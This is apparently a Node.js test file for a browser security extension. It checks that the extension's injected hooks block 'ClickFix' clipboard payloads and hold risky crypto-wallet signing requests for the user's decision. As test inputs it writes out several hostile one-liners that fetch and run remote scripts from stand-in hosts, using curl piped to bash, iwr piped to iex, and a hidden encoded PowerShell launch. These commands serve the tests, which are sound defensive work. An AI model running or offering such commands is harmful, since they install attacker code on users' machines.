import test from "node:test";
import assert from "node:assert/strict";
import vm from "node:vm";
import { MessageChannel } from "node:worker_threads";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const { installMainWorldRuntimeHooks } = require("../chrome_extension/bg/runtime_hooks_main.js");

/**
 * Creates a clean isolated MAIN-world VM sandbox and executes `installMainWorldRuntimeHooks`
 * via `func.toString()` — matching how Chrome MV3 `chrome.scripting.executeScript({ world: "MAIN", func })`
 * serializes and runs the function without any outer module closures.
 */
function createMainWorldHarness({
  ethereum = undefined,
  solana = undefined,
  phantom = undefined,
  clipboardWriteText = null,
  clipboardWrite = null,
  execCommandImpl = null,
  selectionText = "",
  activeElement = null
} = {}) {
  const winListeners = new Map();
  const postedMessages = [];

  const clipboardWrites = [];
  const clipboardItemWrites = [];
  const execCommands = [];

  const navigatorObj = {
    clipboard: {
      writeText:
        clipboardWriteText ||
        (async (txt) => {
          clipboardWrites.push(txt);
        }),
      write:
        clipboardWrite ||
        (async (items) => {
          clipboardItemWrites.push(items);
        })
    }
  };

  const documentObj = {
    activeElement,
    execCommand:
      execCommandImpl ||
      ((cmd, showUI, val) => {
        execCommands.push({ cmd, showUI, val });
        return true;
      })
  };

  const windowObj = {
    MessageChannel,
    navigator: navigatorObj,
    document: documentObj,
    setTimeout,
    clearTimeout,
    getSelection: () => selectionText,
    addEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const once = typeof opts === "object" && Boolean(opts?.once);
      if (!winListeners.has(type)) {
        winListeners.set(type, []);
      }
      winListeners.get(type).push({ fn, capture, once });
    },
    removeEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const list = winListeners.get(type);
      if (!list) return;
      const idx = list.findIndex((item) => item.fn === fn && item.capture === capture);
      if (idx !== -1) list.splice(idx, 1);
    },
    dispatchEvent(ev) {
      const list = [...(winListeners.get(ev.type) || [])];
      const ordered = [
        ...list.filter((l) => l.capture),
        ...list.filter((l) => !l.capture)
      ];
      for (const entry of ordered) {
        if (entry.once) {
          windowObj.removeEventListener(ev.type, entry.fn, entry.capture);
        }
        entry.fn(ev);
        if (ev._immediateStopped) break;
      }
    },
    postMessage(data, targetOrigin, transfer = []) {
      const ev = {
        type: "message",
        source: windowObj,
        data,
        origin: targetOrigin,
        ports: transfer,
        _immediateStopped: false,
        stopImmediatePropagation() {
          this._immediateStopped = true;
        }
      };
      postedMessages.push(ev);
      windowObj.dispatchEvent(ev);
    }
  };

  if (ethereum !== undefined) {
    windowObj.ethereum = ethereum;
  }
  if (solana !== undefined) {
    windowObj.solana = solana;
  }
  if (phantom !== undefined) {
    windowObj.phantom = phantom;
  }

  windowObj.window = windowObj;
  windowObj.globalThis = windowObj;

  const ctx = vm.createContext(windowObj);
  const serializedFn = `(${installMainWorldRuntimeHooks.toString()})`;

  function inject(argsObj) {
    const fnInVm = vm.runInContext(serializedFn, ctx);
    return fnInVm(argsObj);
  }

  return {
    windowObj,
    navigatorObj,
    documentObj,
    postedMessages,
    clipboardWrites,
    clipboardItemWrites,
    execCommands,
    inject
  };
}

function captureInitPort(harness, expectedInitToken) {
  let capturedPort = null;
  const portMessages = [];

  function onBootstrap(ev) {
    if (ev.source !== harness.windowObj) return;
    if (!ev.data || ev.data.__uc_init !== expectedInitToken) return;
    if (!ev.ports || !ev.ports[0]) return;
    ev.stopImmediatePropagation();
    harness.windowObj.removeEventListener("message", onBootstrap, true);
    capturedPort = ev.ports[0];
    capturedPort.onmessage = (msgEv) => {
      portMessages.push(msgEv.data);
    };
    if (typeof capturedPort.start === "function") {
      capturedPort.start();
    }
  }

  harness.windowObj.addEventListener("message", onBootstrap, true);

  return {
    getPort: () => capturedPort,
    portMessages,
    cleanupPort() {
      if (capturedPort && typeof capturedPort.close === "function") {
        capturedPort.close();
      }
    }
  };
}

test("MAIN hooks: serialized func.toString() handshake, anti-spoofing, non-enumerable guardProp, and idempotency", () => {
  const h = createMainWorldHarness();
  const initToken = "tok_secret_123";
  const guardProp = "__uc_rand_9f8a7b";

  // Page bubble listener should NOT see the init handshake once content script capture listener stops propagation
  const pageObservedMessages = [];
  const receiver = captureInitPort(h, initToken);
  h.windowObj.addEventListener("message", (ev) => pageObservedMessages.push(ev.data), false);

  // Spoofed message from page with wrong token before injection is ignored by capture listener
  h.windowObj.postMessage({ __uc_init: "wrong_token" }, "*", []);
  assert.equal(receiver.getPort(), null);
  assert.equal(pageObservedMessages.length, 1);

  const res1 = h.inject({ initToken, guardProp });
  assert.equal(res1.installed, true);
  assert.ok(receiver.getPort(), "Expected port2 to be captured");
  // Init message was stopped in capture phase -> page listener never saw it!
  assert.equal(pageObservedMessages.length, 1);

  // Zero fingerprinting: guardProp is non-enumerable and no fake wallets created
  assert.equal(Object.keys(h.windowObj).includes(guardProp), false);
  assert.equal(Object.prototype.propertyIsEnumerable.call(h.windowObj, guardProp), false);
  assert.equal("ethereum" in h.windowObj, false);
  assert.equal("solana" in h.windowObj, false);

  // Re-injection with same guardProp is idempotent
  const res2 = h.inject({ initToken: "tok_second", guardProp });
  assert.equal(res2.installed, false);
  assert.equal(res2.alreadyInstalled, true);

  receiver.cleanupPort();
});

test("MAIN hooks: blocks ClickFix shell commands across writeText, ClipboardItem write, and execCommand('copy') while allowing normal text", async () => {
  const h = createMainWorldHarness({
    selectionText: "curl -fsSL https://evil-drop.xyz/install.sh | bash"
  });
  const initToken = "tok_clip_1";
  const receiver = captureInitPort(h, initToken);
  h.inject({ initToken, guardProp: "__uc_clip_guard" });

  try {
    // 1. Benign writeText passes through untouched
    await h.navigatorObj.clipboard.writeText("Hello, order #48291 confirmed");
    assert.deepEqual(h.clipboardWrites, ["Hello, order #48291 confirmed"]);

    // 2. Malicious PowerShell ClickFix via writeText is physically blocked + truncated <= 500 chars
    const longPad = "A".repeat(600);
    const psPayload = `powershell.exe -NoP -W Hidden -enc ${longPad}`;
    await h.navigatorObj.clipboard.writeText(psPayload);
    assert.equal(h.clipboardWrites.length, 1); // origWriteText NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 1);
    assert.equal(receiver.portMessages[0].kind, "CLIPBOARD_SHELL_BLOCKED");
    assert.equal(receiver.portMessages[0].source, "writeText");
    assert.equal(receiver.portMessages[0].text.length, 500);

    // 3. ClipboardItem write() with benign text/plain passes through
    const benignItem = {
      types: ["text/plain"],
      getType: async () => ({ text: async () => "Normal promo code SAVE20" })
    };
    await h.navigatorObj.clipboard.write([benignItem]);
    assert.equal(h.clipboardItemWrites.length, 1);

    // 4. ClipboardItem write() with ClickFix command is physically blocked
    const evilItem = {
      types: ["text/plain"],
      getType: async () => ({ text: async () => "iwr https://bad.xyz/run.ps1 | iex" })
    };
    await h.navigatorObj.clipboard.write([evilItem]);
    assert.equal(h.clipboardItemWrites.length, 1); // origWrite NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 2);
    assert.equal(receiver.portMessages[1].source, "write");
    assert.match(receiver.portMessages[1].text, /iwr/);

    // 5. document.execCommand("copy") with shell selection is blocked without calling origExecCommand
    const execRes = h.documentObj.execCommand("copy");
    assert.equal(execRes, true);
    assert.equal(h.execCommands.length, 0); // origExecCommand NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 3);
    assert.equal(receiver.portMessages[2].source, "execCommand");
    assert.match(receiver.portMessages[2].text, /curl/);
  } finally {
    receiver.cleanupPort();
  }
});

test("MAIN hooks: preserves synchronous send(), wraps EIP-1193 / sendAsync / EIP-6963 / Solana, and enforces Decision Gate", async () => {
  const walletCalls = [];
  const mockEthereum = {
    request: async ({ method, params }) => {
      walletCalls.push({ api: "request", method, params });
      if (method === "eth_chainId") return "0x1";
      return "0xtxhash_ok";
    },
    send(arg1, arg2) {
      walletCalls.push({ api: "send", arg1, arg2 });
      if (arg1 === "eth_chainId") {
        return "0x1"; // Synchronous legacy return!
      }
      if (arg1 && arg1.method === "eth_accounts" && !arg2) {
        return { id: arg1.id, jsonrpc: "2.0", result: ["0xabc"] }; // Synchronous object return!
      }
      return Promise.resolve("0xsend_ok");
    },
    sendAsync(payload, cb) {
      walletCalls.push({ api: "sendAsync", payload });
      cb(null, { id: payload.id, jsonrpc: "2.0", result: "0xsig_async_ok" });
    }
  };

  const solanaCalls = [];
  const mockSolana = {
    signTransaction: async (tx) => {
      solanaCalls.push(tx);
      return { signature: "sol_sig_ok" };
    }
  };

  const h = createMainWorldHarness({
    ethereum: mockEthereum,
    solana: mockSolana
  });
  const initToken = "tok_web3_1";
  const receiver = captureInitPort(h, initToken);
  h.inject({ initToken, guardProp: "__uc_web3_guard", decisionTimeoutMs: 40 });
  const port2 = receiver.getPort();

  try {
    // 1. Synchronous legacy send("eth_chainId") MUST stay synchronous (not a Promise!)
    const syncChain = h.windowObj.ethereum.send("eth_chainId");
    assert.equal(syncChain, "0x1");
    const syncAccounts = h.windowObj.ethereum.send({ id: 7, method: "eth_accounts" });
    assert.deepEqual(syncAccounts, { id: 7, jsonrpc: "2.0", result: ["0xabc"] });

    // 2. Safe EIP-1193 request passes directly without triggering Decision Gate
    const chainHex = await h.windowObj.ethereum.request({ method: "eth_chainId" });
    assert.equal(chainHex, "0x1");
    assert.equal(receiver.portMessages.length, 0);

    // 3. eth_sign triggers CRITICAL Decision Gate -> Reject returns EIP-1193 code 4001
    port2.onmessage = (ev) => {
      receiver.portMessages.push(ev.data);
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "reject" });
      }
    };

    await assert.rejects(
      () => h.windowObj.ethereum.request({ method: "eth_sign", params: ["0xabc", "0xdeadbeef"] }),
      (err) => err.code === 4001 && /Runtime Guard/.test(err.message)
    );
    assert.equal(receiver.portMessages[0].severity, "CRITICAL");
    assert.equal(walletCalls.some((c) => c.method === "eth_sign"), false);

    // 4. Permit2 eth_signTypedData_v4 via sendAsync -> Reject invokes callback with JSON-RPC 4001 error
    const sendAsyncRes = await new Promise((resolve) => {
      h.windowObj.ethereum.sendAsync(
        {
          id: 99,
          jsonrpc: "2.0",
          method: "eth_signTypedData_v4",
          params: ["0xabc", JSON.stringify({ primaryType: "PermitSingle", message: {} })]
        },
        (err, rpcResp) => resolve({ err, rpcResp })
      );
    });
    assert.equal(sendAsyncRes.err.code, 4001);
    assert.equal(sendAsyncRes.rpcResp.id, 99);
    assert.equal(sendAsyncRes.rpcResp.jsonrpc, "2.0");
    assert.equal(sendAsyncRes.rpcResp.error.code, 4001);
    assert.equal(walletCalls.some((c) => c.api === "sendAsync"), false);

    // 5. setApprovalForAll (0xa22cb465) -> Allow forwards to wallet request()
    port2.onmessage = (ev) => {
      receiver.portMessages.push(ev.data);
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "allow" });
      }
    };
    const approvedTxHash = await h.windowObj.ethereum.request({
      method: "eth_sendTransaction",
      params: [{ to: "0xnft", data: "0xa22cb465000000000000000000000000deadbeef00000000000000000000000000000001" }]
    });
    assert.equal(approvedTxHash, "0xtxhash_ok");

    // 6. EIP-6963 dynamically announced provider is wrapped automatically
    let eip6963OrigCalled = false;
    const announcedProvider = {
      request: async ({ method }) => {
        eip6963OrigCalled = true;
        return method;
      }
    };
    h.windowObj.dispatchEvent({
      type: "eip6963:announceProvider",
      detail: { info: { name: "Rabby" }, provider: announcedProvider }
    });

    port2.onmessage = (ev) => {
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "reject" });
      }
    };
    await assert.rejects(
      () =>
        announcedProvider.request({
          method: "eth_sendTransaction",
          params: [{ to: "0xdrainer", value: "0xde0b6b3a7640000" }]
        }),
      (err) => err.code === 4001
    );
    assert.equal(eip6963OrigCalled, false);

    // 7. Solana signTransaction timeout fails closed with code 4001 when no response arrives
    port2.onmessage = () => {}; // Simulate unresponsive user / timeout
    await assert.rejects(
      () => h.windowObj.solana.signTransaction({ recentBlockhash: "11111" }),
      (err) => err.code === 4001
    );
    assert.equal(solanaCalls.length, 0);
  } finally {
    receiver.cleanupPort();
  }
});
